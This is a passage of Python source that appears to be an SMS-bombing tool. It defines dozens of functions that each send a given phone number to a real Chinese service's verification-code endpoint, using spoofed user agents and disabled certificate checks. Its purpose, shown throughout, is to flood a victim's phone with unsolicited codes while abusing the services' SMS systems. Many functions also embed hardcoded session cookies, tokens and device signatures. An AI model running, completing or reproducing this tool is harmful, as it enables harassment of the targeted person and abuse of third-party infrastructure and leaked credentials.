import base64
import json
import random
import string
import time
import uuid

import requests

requests.packages.urllib3.disable_warnings()

def random_ua():
    v = ['Mozilla/5.0 (Linux; Android 16; PKW110 Build/BP2A.250605.015; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app Html5Plus/1.0', 'Mozilla/5.0 (Linux; Android 15; OPD2404 Build/UKQ1.231108.001) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.58 Mobile Safari/537.36', 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36']
    return random.choice(v)

def gen_uid():
    return str(uuid.uuid4()).replace('-', '').upper()

def ep_001_asms_m_isignet(phone):
    url = 'https://asms-m.isignet.cn:7676/ASMSServer/user/sendVerifyCode'
    headers = {'User-Agent': random_ua(), 'Content-Type': 'application/json', 'Referer': 'https://servicewechat.com/wxc15545eddbffa68f/23/page-frame.html'}
    payload = {'mobile': phone, 'version': '1.0'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_002_passport_fanli(phone):
    url = f'https://passport.fanli.com/mobileapi/i/user/mobileFastReg?jsoncallback=jQuery21107878787528225448_1752429344083&mobile={phone}&countrycode=86&mobilestep=1&_=1752429344086'
    headers = {'User-Agent': random_ua(), 'X-Requested-With': 'com.fanli.android.apps', 'Referer': 'https://m.fanli.com/'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_003_pub_yaofangwang(phone):
    url = 'https://pub.yaofangwang.com/4000/4000/0/guest.account.sendSMS'
    params = {'mobile': phone, 'type': '1', 'get_from': 'wx_miniapp_1', '__client': 'app_wx', 'app_version': '7.1.59', 'osVersion': 'miniapp', 'deviceName': 'OPD2404', 'os': 'android', 'version': '8.0.63', 'market': 'OnePlus', 'networkType': 'true', 'lat': '31.221140483329414', 'lng': '121.54408972227351', 'user_city_name': '上海市', 'user_region_id': '', 'idfa': 'wx_0e1Y0WZv3PVNI53p184w3mWmrZ0Y0WZZ', 'device_no': 'wx_0e1Y0WZv3PVNI53p184w3mWmrZ0Y0WZZ'}
    headers = {'content-type': 'application/json', 'charset': 'utf-8', 'Referer': 'https://servicewechat.com/wx22c626a6d6d0f593/230/page-frame.html', 'Cookie': '', 'User-Agent': random_ua()}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_004_weapp_91160(phone):
    url = 'https://weapp.91160.com/user/sendRegisterSms.html'
    params = {'token': '2da08e26e3c6a3d7efd10df71344bc96', 'user_id': '258636457', 'user_key': 'def0099a78949369cf609a1a7f4328f0HlgOKOrd20251101034653', 'phone': phone, 'type': 'bind', 'captcha': '', 'cid': '100012084', 'channelId': '100012084'}
    headers = {'content-type': 'application/json;charset=UTF-8', 'traceid': 'guahao/account/person/phone_cd267a6b-17dd-4965-9e84-1ba5a7202971-1759348076080', 'charset': 'utf-8', 'Referer': 'https://servicewechat.com/wx41d50f4960b90df8/417/page-frame.html', 'Cookie': 'PHPSESSID=agh9ou5l00t89t7jpv9roi4n16; city_info=a%3A32%3A%7Bs%3A7%3A%22area_id%22%3Bi%3A3172%3Bs%3A6%3A%22areaId%22%3Bi%3A3172%3Bs%3A9%3A%22parent_id%22%3Bi%3A3157%3Bs%3A8%3A%22parentId%22%3Bi%3A3157%3Bs%3A9%3A%22area_name%22%3Bs%3A6%3A%22%E6%BE%84%E8%BF%88%22%3Bs%3A8%3A%22areaName%22%3Bs%3A6%3A%22%E6%BE%84%E8%BF%88%22%3Bs%3A7%3A%22t_level%22%3Bi%3A100%3Bs%3A6%3A%22tLevel%22%3Bi%3A100%3Bs%3A7%3A%22id_path%22%3Bs%3A12%3A%221%2C3157%2C3172%2C%22%3Bs%3A6%3A%22idPath%22%3Bs%3A12%3A%221%2C3157%2C3172%2C%22%3Bs%3A8%3A%22position%22%3Bi%3A50%3Bs%3A7%3A%22is_used%22%3Bi%3A1%3Bs%3A6%3A%22isUsed%22%3Bi%3A1%3Bs%3A8%3A%22log_stat%22%3Bi%3A0%3Bs%3A7%3A%22logStat%22%3Bi%3A0%3Bs%3A10%3A%22area_level%22%3Bs%3A1%3A%223%22%3Bs%3A9%3A%22areaLevel%22%3Bs%3A1%3A%223%22%3Bs%3A8%3A%22pos_name%22%3Bs%3A6%3A%22%E5%8D%8E%E5%8D%97%22%3Bs%3A7%3A%22posName%22%3Bs%3A6%3A%22%E5%8D%8E%E5%8D%97%22%3Bs%3A3%3A%22hot%22%3Bs%3A1%3A%220%22%3Bs%3A3%3A%22map%22%3Bs%3A20%3A%22110.006754%2C19.738521%22%3Bs%3A9%3A%22area_code%22%3Bs%3A3%3A%22cmx%22%3Bs%3A8%3A%22areaCode%22%3Bs%3A3%3A%22cmx%22%3Bs%3A7%3A%22is_show%22%3Bi%3A1%3Bs%3A6%3A%22isShow%22%3Bi%3A1%3Bs%3A5%3A%22i_key%22%3Bs%3A1%3A%22C%22%3Bs%3A4%3A%22iKey%22%3Bs%3A1%3A%22C%22%3Bs%3A9%3A%22mark_city%22%3Bi%3A0%3Bs%3A8%3A%22markCity%22%3Bi%3A0%3Bs%3A4%3A%22norm%22%3Bs%3A12%3A%22469023000000%22%3Bs%3A8%3A%22unit_sum%22%3Bi%3A9%3Bs%3A7%3A%22unitSum%22%3Bi%3A9%3B%7D; __jsluid_s=332d62db6b38df5af8d84dc3cbfecc4b', 'User-Agent': random_ua()}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_005_hyqb_jinnuodai(phone):
    url = 'https://hyqb.jinnuodai.com.cn/api/v2/sms/send'
    headers = {'Connection': 'Keep-Alive', 'Accept': 'application/json, text/plain, */*', 'Accept-Encoding': 'gzip', 'Authorization': '', 'distributorId': '289', 'tag': 'sbqb-speed', 'Content-Type': 'application/json;charset=utf-8;', 'User-Agent': random_ua()}
    params = {'phone': phone}
    try:
        return requests.post(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_006_touker(phone):
    url = 'https://m.touker.com/account/stock/guide/index/sendSmsCode.do'
    headers = {'Accept': 'application/json, text/javascript, */*; q=0.01', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Pragma': 'no-cache', 'Cache-Control': 'no-cache', 'sec-ch-ua-platform': '"Android"', 'X-Requested-With': 'XMLHttpRequest', 'sec-ch-ua': '"Chromium";v="130", "Android WebView";v="130", "Not?A_Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'Origin': 'https://m.touker.com', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://m.touker.com/account/stock/guide/index.htm?referrer=https://m.touker.com/hbzqkhview/index.html', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': 'acw_tc=0a5cc91617613252880581805efe76563a0f06a09fff5298a7eb35877d4ac3; _b_=e768bf6f-a4fc-4de5-941d-e500a59d48128E01CE61; deviceInfo=%7B%22macAddress%22%3A%22%22%2C%22systemName%22%3A%22Android%22%2C%22model%22%3A%22%22%2C%22appVerion%22%3A%2215%22%2C%22localizedModel%22%3A%22%22%2C%22uuid%22%3A%22%22%2C%22systemVersion%22%3A%2215%22%2C%22phoneNum%22%3A%22%22%2C%22ipAdress%22%3A%22%22%2C%22idfa%22%3A%22%22%2C%22imsi%22%3A%22%22%2C%22iccid%22%3A%22%22%2C%22rmpn%22%3A%22%22%2C%22dev%22%3A%22HB-H5%22%7D; sajssdk_2015_cross_new_user=1; sensorsdata2015jssdkcross=%7B%22distinct_id%22%3A%2219a172b0d29829-048cad55e52bc14-1713104a-923544-19a172b0d2b67b%22%2C%22first_id%22%3A%22%22%2C%22props%22%3A%7B%22%24latest_traffic_source_type%22%3A%22%E7%9B%B4%E6%8E%A5%E6%B5%81%E9%87%8F%22%2C%22%24latest_search_keyword%22%3A%22%E6%9C%AA%E5%8F%96%E5%88%B0%E5%80%BC_%E7%9B%B4%E6%8E%A5%E6%89%93%E5%BC%80%22%2C%22%24latest_referrer%22%3A%22%22%7D%2C%22identities%22%3A%22eyIkaWRlbnRpdHlfY29va2llX2lkIjoiMTlhMTcyYjBkMjk4MjktMDQ4Y2FkNTVlNTJiYzE0LTE3MTMxMDRhLTkyMzU0NC0xOWExNzJiMGQyYjY3YiJ9%22%2C%22history_login_id%22%3A%7B%22name%22%3A%22%22%2C%22value%22%3A%22%22%7D%2C%22%24device_id%22%3A%2219a172b0d29829-048cad55e52bc14-1713104a-923544-19a172b0d2b67b%22%7D; partnerCode=', 'User-Agent': random_ua()}
    data = {'phone': phone, 'deviceUUID': 'v1__PImPF1SOA0x3wvaJrHJZEA'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_007_unifyapp_guominpension(phone):
    url = 'https://unifyapp.guominpension.com/publicapi/unifyapp-admin/app/sendCheckSmsCode'
    headers = {'Connection': 'Keep-Alive', 'Accept': 'application/json', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json;charset=utf-8', 'lockandlock': 'xxx', '_ZaServerEncrypt': '1', '_IsZaWebEncrypt': '1', '_ZaGateWayEncrypt': '0', 't': 'android', 'dslDeviceID': '9f4ed233-6a29-43d7-8a8a-0e71f22df7c7', 'v': '1.6.1', 'appPushToken': '022205e64067ef434c45646c33683f39b443', 'osVersion': '15', 'osDevice': 'OPD2404', 'deviceId': '19b9dea7fb19a3a8', 'zaid': '19b9dea7fb19a3a8', 'bizOrigin': 'oppo', 'traceId': 'be3739c7-3329-446e-abc1-063317579a14', 'appCode': 'com.guomin.insurance', 'idfa': '19b9dea7fb19a3a8', 'sign': 'cc37988c6af6bebbcc5c40a54839e404', 'User-Agent': random_ua()}
    payload = {'msgType': '01', 'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_008_ptlogin_4399(phone):
    url = f'https://ptlogin.4399.com/oauth2/sendPhoneLoginCode.do?phone={phone}&v=1'
    headers = {'Host': 'ptlogin.4399.com', 'Connection': 'keep-alive', 'User-Agent': random_ua(), 'Accept': '*/*', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://ptlogin.4399.com/oauth2/authorize.do?client_id=a9a16636dbaeb917e2ffb16f0d52006e&redirect_uri=https%3A%2F%2Fh.api.4399.com%2FunifiedLogin%2Fuser%2Flogin%2Fcallback%3FcallbackUrl%3Dhttps%253A%252F%252Fh.4399.com%252Fwap%252Fuser.htm&response_type=token&show_ext_login=true&loginRealNameLevel=4&regRealNameLevel=4', 'Accept-Encoding': 'gzip, deflate, br', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': '_4399stats_vid=1780846153788791; USESSIONID=30e0f9de-d91a-441e-b9dd-e3bc87485658'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_009_yun_api_startupfun(phone):
    url = 'https://yun-api.startupfun.cn/api/v1/user/mobile/get_verify_code'
    params = {'appId': 'wxbfd55a2196642168', 'ci': 'e95cd2e0-ea60-11f0-8cb7-b718e17888fd', 'cp': 'w', 'cv': '3.8.8', 'wpcp': '', 'wxSource': 'wx'}
    payload = {'deviceId': 'o2HBJNZBAmbC3ao6M', 'mobile': phone, 'type': 1, 'uid': '', 'cp': 'w', 'ci': 'e95cd2e0-ea60-11f0-8cb7-b718e17888fd', 'cv': '3.8.8', 'appId': 'wxbfd55a2196642168', 'wxSource': 'wx', 'wpcp': ''}
    headers = {'Content-Type': 'application/json', 'uid': '', 'X-Tuiwen-Token': '', 'charset': 'utf-8', 'Referer': 'https://servicewechat.com/wxbfd55a2196642168/186/page-frame.html', 'User-Agent': random_ua()}
    try:
        return requests.post(url, params=params, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_010_jkb_sxjgsw(phone):
    url = 'https://jkb.sxjgsw.gov.cn:8084/Service/userinfo/smscode2'
    data = {'emphone': phone}
    headers = {'Host': 'jkb.sxjgsw.gov.cn:8084', 'openid': 'o78r74htrgPv_dhRV1yllcgKhjQM', 'officeZone': '', 'charset': 'utf-8', 'Referer': 'https://servicewechat.com/wxe58649eb4216c254/59/page-frame.html', 'User-Agent': random_ua()}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_011_jdapi_jd100(phone):
    url = 'https://jdapi.jd100.com/uc/v1/getSMSCode'
    params = {'account': phone, 'sign_type': '1', 'use_type': '4', 'time': str(int(time.time() * 1000))}
    headers = {'Host': 'jdapi.jd100.com', 'Connection': 'keep-alive', 'User-Agent': random_ua(), 'content-type': 'application/x-www-form-urlencoded', 'Accept': '*/*', 'Origin': 'https://mbpgld.jd100.com', 'Sec-Fetch-Site': 'same-site', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://mbpgld.jd100.com/', 'Accept-Encoding': 'gzip, deflate, br', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_012_9377(phone):
    url = 'http://www.9377.com/h5/register.php'
    headers = {'Host': 'www.9377.com', 'Connection': 'keep-alive', 'Accept': 'application/json, text/javascript, */*; q=0.01', 'X-Requested-With': 'XMLHttpRequest', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x6309062b) XWEB/9079', 'Content-Type': 'application/x-www-form-urlencoded', 'Origin': 'http://www.9377.com', 'Referer': 'http://www.9377.com/', 'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': 'SESSID=51thqb5me77g9vbisv45l001u7; dwby_ad_dialog=1735738330480'}
    data = {'do': 'register', 'cellphone': '1', 'send_captcha': 'sent', 'tel': phone}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_013_w_chengtakj(phone):
    url = 'https://w.chengtakj.com/api/wapp/common/sms'
    headers = {'X-Requested-With': 'XMLHttpRequest', 'Content-Type': 'application/json; charset=UTF-8', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-G9910) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.58 Mobile Safari/537.36', 'Host': 'w.chengtakj.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    params = {'phone': phone, 'type': '1'}
    try:
        return requests.get(url, headers=headers, params=params, timeout=10, verify=False)
    except:
        pass

def ep_014_jidaiapi_tianxiangkj(phone):
    url = 'https://jidaiapi.tianxiangkj.cn/jidaiapi/login/phoneCode'
    headers = {'Content-Type': 'application/json; charset=UTF-8', 'User-Agent': 'okhttp/3.14.9', 'Host': 'jidaiapi.tianxiangkj.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'androidId': '', 'appId': '289', 'channelId': '4', 'googleId': '', 'oaid': 'E10552ADFAA24BB188C827BB29CEA955abdd8566d7486bb83c891546acd7ef91', 'phone': phone, 'pkgName': 'weijieqian.qimiaoxiaodai.cn', 'version': '1'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_015_a_xrwangluo(phone):
    url = 'https://a.xrwangluo.com/code/code'
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3708 Build/UKQ1.230924.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/117.0.0.0 Mobile Safari/537.36', 'C-Token': 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ2aXNpdHMiOjIsImR1aWQiOiJhaWdxTXM3ais0WURBS0lFVXI2VEo2dWgiLCJkaWQiOjUzMzY0MzAxLCJhcHBpZCI6NTM3NTkwMjcsImJyYW5jaCI6ImNvbS5saWdodHBhbG0uZmVucWlhIiwidmVyc2lvbiI6IjcuOS42IiwiY2hhbm5lbCI6IjIwMDAwIiwicGlkIjoiZmVucWkiLCJwZCI6ImZlbnFpIiwiZ3JvdXAiOiJkZWZhdWx0IiwidGFncyI6W10sImxhc3QiOjYzMiwiaW5pdCI6MTc4MTAxNzEzOSwib3MiOiJhbmRyb2lkIiwicXVlcnlfb3MiOiJhbmRyb2lkIiwiYXBwX29zIjoiYW5kcm9pZCIsImFwcF92ZXJzaW9uIjoiNy45LjYiLCJxdWVyeV92ZXJzaW9uIjoiOC43LjUiLCJhcHBfaW5uZXJfdmVyc2lvbiI6IjEuMC4yIiwieHJfc2lkIjoiU1dwYWFFMXFaM2xaVkUwd1RsUmpNbGx0U1RCYWFscHRUa1JvYVUxSFVtbE5lVWs2TVhkWGVIVjFPbkpOV0RKc05rTnNWWFJpZVZRNFVGQjFXVEZ6V0hwbGNUbDBRUSJ9.alsLd816hHW8_HxX1Xwb5mT3b7pL09RYxvGmF_l2dms', 'cookie': 'ctoken=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ2aXNpdHMiOjIsImR1aWQiOiJhaWdxTXM3ais0WURBS0lFVXI2VEo2dWgiLCJkaWQiOjUzMzY0MzAxLCJhcHBpZCI6NTM3NTkwMjcsImJyYW5jaCI6ImNvbS5saWdodHBhbG0uZmVucWlhIiwidmVyc2lvbiI6IjcuOS42IiwiY2hhbm5lbCI6IjIwMDAwIiwicGlkIjoiZmVucWkiLCJwZCI6ImZlbnFpIiwiZ3JvdXAiOiJkZWZhdWx0IiwidGFncyI6W10sImxhc3QiOjYzMiwiaW5pdCI6MTc4MTAxNzEzOSwib3MiOiJhbmRyb2lkIiwicXVlcnlfb3MiOiJhbmRyb2lkIiwiYXBwX29zIjoiYW5kcm9pZCIsImFwcF92ZXJzaW9uIjoiNy45LjYiLCJxdWVyeV92ZXJzaW9uIjoiOC43LjUiLCJhcHBfaW5uZXJfdmVyc2lvbiI6IjEuMC4yIiwieHJfc2lkIjoiU1dwYWFFMXFaM2xaVkUwd1RsUmpNbGx0U1RCYWFscHRUa1JvYVUxSFVtbE5lVWs2TVhkWGVIVjFPbkpOV0RKc05rTnNWWFJpZVZRNFVGQjFXVEZ6V0hwbGNUbDBRUSJ9.alsLd816hHW8_HxX1Xwb5mT3b7pL09RYxvGmF_l2dms; Path=/', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'a.xrwangluo.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'number': phone, 'case': 'login'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_016_sdbao(phone):
    url = 'https://api.sdbao.com/api/account/v3/verify-code-send'
    v = str(int(time.time() * 1000))
    headers = {'api-version': '2', 'app-time': v, 'appVersion': '3.9.6', 'AuthorizationV2': '', 'app-id': 'android', 'channelType': 'app_android_oppo', 'deviceId': '19f6882bf5abd894', 'platform': '3', 'uniqueId': '19f6882bf5abd894', 'user-agent': '[Wifi;RMX3708;Android;34;1240*2660*560;app_android_oppo;zh]', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'api.sdbao.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'api-version': '2', 'app-time': v, 'appVersion': '3.9.6', 'AuthorizationV2': '', 'app-id': 'android', 'channelType': 'app_android_oppo', 'deviceId': '19f6882bf5abd894', 'platform': '3', 'uniqueId': '19f6882bf5abd894', 'user-agent': '[Wifi;RMX3708;Android;34;1240*2660*560;app_android_oppo;zh]', 'mobile': phone, 'key': 'REG-CFANPBDE'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_017_wechat_todesk(phone):
    url = 'https://wechat.todesk.com/api/phone/phonecode'
    data = {'phone': phone}
    headers = {'Content-Type': 'application/x-www-form-urlencoded'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_018_wappass_baidu(phone):
    url = 'https://wappass.baidu.com/wp/api/login/sms'
    data = {'staticpage': 'https://icash.baidu.com/static/hiloan/app/static/login/v3Jump.html', 'charset': 'UTF-8', 'tpl': 'fbuym', 'apiver': 'v3', 'tt': '1523953619675', 'username': phone, 'dialogVerifyCode': '', 'vcodesign': '', 'vcodestr': '', 'countrycode': '', 'ctype': '', 'dv': 'tk0.44914422713025791523953610678@gge0lq7k3YtmzBBH76D4aItHaIsGa1NGzXsOHVAk0lp6hi76JYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0d769i76DYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0~tkLi760YtmzBBH76D4aItHaIsGa1NGzXsOHVAk0PtxFi76KYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0'}
    headers = {'Content-Type': 'application/x-www-form-urlencoded'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_019_ggr_jiliguala(phone):
    url = 'https://ggr.jiliguala.com/api/user/sms'
    params = {'mobile': phone, 'nonce': '1B3B0C71B5E74FBF8187A31EB4D08752'}
    try:
        return requests.get(url, params=params, timeout=10, verify=False)
    except:
        pass

def ep_020_id_kuaishou(phone):
    url = 'https://id.kuaishou.com/pass/kuaishou/sms/requestMobileCode'
    data = {'sid': 'kuaishou.recharge.web', 'phone': phone, 'type': '53', 'countryCode': '+86'}
    try:
        return requests.post(url, data=data, timeout=15, verify=False)
    except:
        pass
def ep_021_id_acfun(phone):
    url = 'https://id.app.acfun.cn/rest/web/sms/send'
    data = {'type': '39', 'countryCode': '+86', 'phone': phone}
    headers = {'Content-Type': 'application/x-www-form-urlencoded'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_022_mysmp(phone):
    url = 'https://www.mysmp.cn/xhaiapi/apiservice/auth/sendAuthCode'
    data = {'mobile': phone, 'type': '1'}
    headers = {'User-Agent': 'okhttp-okgo/jeasonlzy', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Accept-Language': 'zh-CN,zh;q=0.8', 'apiInfo': '{"appId":"1","brand":"luoyue","buildVersion":"1","channel":"4","model":"PJE110","osInfo":"","phone":"","plat":"android","platformCode":"android","version":"1.0.0","userId":0}', 'Authorization': ''}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_023_swee9_icu(phone):
    url = 'https://app.swee9.icu//api/passport/send_code'
    data = {'type': 'login', 'mobile': phone}
    headers = {'User-Agent': 'okhttp/4.9.1', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'source-id': '1', 'ver-code': '2011', 'token': '', 'phone-brand': 'PJE110', 'version': '2.0.11', 'channel': '4', 'package-name': 'com.icu.swee.nianhe', 'uuid': '832de281ab438d71', 'network-status': 'wifi', 'theme': 'vqu-white', 'oaid': '', 'timestamp': '1781109153480', 'random': '16845', 'sign': 'a1da6f9ab0dd7dfbf2e70c814f5f9f70'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_024_ai_entity_cremomo(phone):
    url = 'https://ai-entity.cremomo.cn/user/send_code'
    v = base64.b64encode(phone.encode()).decode()
    params = {'platform': 'android', 'os_version': '16', 'mode': 'PJE110', 'firm': 'OnePlus', 'channel': '413415', 'version_code': '1.0.0.1'}
    payload = {'itu_code': '+86', 'phone': v, 'product_name': 'CreMoMo'}
    headers = {'User-Agent': 'okhttp/4.8.0', 'Content-Type': 'application/json; charset=UTF-8', 'timezone-name': 'Asia/Shanghai', 'timezone': '480', 'accept-language': 'zh-CN'}
    try:
        return requests.post(url, params=params, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_025_ziyue(phone):
    url = 'https://ziyue.中国/index/sendcode'
    payload = {'uszh': {'user_sjh': phone, 'user_zh': '', 'user_pas': '', 'code': ''}, 'phone': phone}
    headers = {'Host': 'ziyue.xn--fiqs8s', 'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app Html5Plus/1.0 (Immersed/40.0)', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'Cookie': 'PHPSESSID=68d3fd11828f720fbfff7eb20b14e6f4'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_026_kayouxkd(phone):
    url = 'https://app.kayouxkd.com/kayou-app/api/v1//sms/aliSend'
    data = {'mobile': phone, 'client': '1', 'event': 'login', 'cid': '2eef15a5bedd53323bfd7b66bd35239cb'}
    headers = {'User-Agent': 'okhttp/3.14.9', 'Accept-Encoding': 'gzip', 'token': '', 'type': 'Android', 'version': '1.0.3', 'versionnum': '103'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_027_hs_fpv(phone):
    url = 'https://hs-fpv.com/api/v1/auth/sms/send'
    payload = {'phone': phone, 'scene': 'login'}
    headers = {'User-Agent': 'Dart/3.12 (dart:io)', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'x-app-flavor': 'prod', 'x-app-version': '0.2.31'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_028_dhhapi_gean5(phone):
    url = 'https://dhhapi.gean5.top/api/app/user/sendSmsCode'
    payload = {'mobile': phone}
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 (Immersed/40.0) Html5Plus/1.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'token': ''}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_029_hmdj_genesisnode1(phone):
    url = 'https://hmdj.genesisnode1.cn/prod-api/sms/sendCode'
    payload = {'mobile': phone}
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app (Immersed/40.0) Html5Plus/1.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json;charset=utf-8'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_030_sxqqh(phone):
    url = 'https://api.sxqqh.cn/api/user/SendPhoneMsg'
    payload = {'PhoneNo': phone, 'AreaId': '08daf9e350584df78aee7239985b7658', 'SourceType': '注册'}
    headers = {'User-Agent': 'okhttp/4.9.0', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json; charset=utf-8'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_031_passport_xinpianchang(phone):
    url = 'https://passport.xinpianchang.com/api/user-center/captcha/send'
    payload = {'phone': phone, 'regionCode': '+86', 'type': 5}
    headers = {'User-Agent': 'NewStudios/2.9.2 (com.xinpianchang.newstudios; build:2920; Android 16; Android 16; OnePlus PJE110)', 'Accept': 'application/json', 'Accept-Encoding': 'gzip', 'cache-control': 'max-age=0', 'device-id': 'fcc2b455796a3ed2ab72f7423a8d94f4', 'accept-language': 'zh-CN', 'accept-version': '2.4.2', 'authorization': '0EC53039DD27BE709DD27B4BC1DD27BA11CDD27BD1E21A692F85', 'sa-distinct-id': 'fcc2b455796a3ed2ab72f7423a8d94f4', 'content-type': 'application/json; charset=UTF-8', 'Cookie': 'Device_ID=4d1e5fb0-5a3a-45e1-b4c2-471eb2057929; Authorization=0EC53039DD27BE709DD27B4BC1DD27BA11CDD27BD1E21A692F85'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_032_zfs_601book(phone):
    url = 'https://zfs.601book.com/api/fastApp/nologin/sendSms'
    data = {'phone': phone, 'appId': 'com.youmai.fan', 'replaceShortDramaWithVideo': '0', 'channelNum': '600001'}
    headers = {'User-Agent': 'okhttp/4.11.0', 'Accept-Encoding': 'gzip', 'access_token': '161478025_975c7926a89c44528f83942a9f791852', 'version': '1.2.0.1', 'package_name': '', 'Content-Type': 'application/x-www-form-urlencoded'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_033_hengxingai(phone):
    url = 'https://www.hengxingai.net/v2/login/getLoginCode'
    payload = {'user_login': phone}
    headers = {'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 16; PJE110 Build/TP1A.220905.001)', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'TE': 'gzip, deflate; q=0.5'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_034_appapi_cqryjkxxzx(phone):
    url = 'https://appapi.cqryjkxxzx.top/App/SendSMS'
    params = {'mobile': phone}
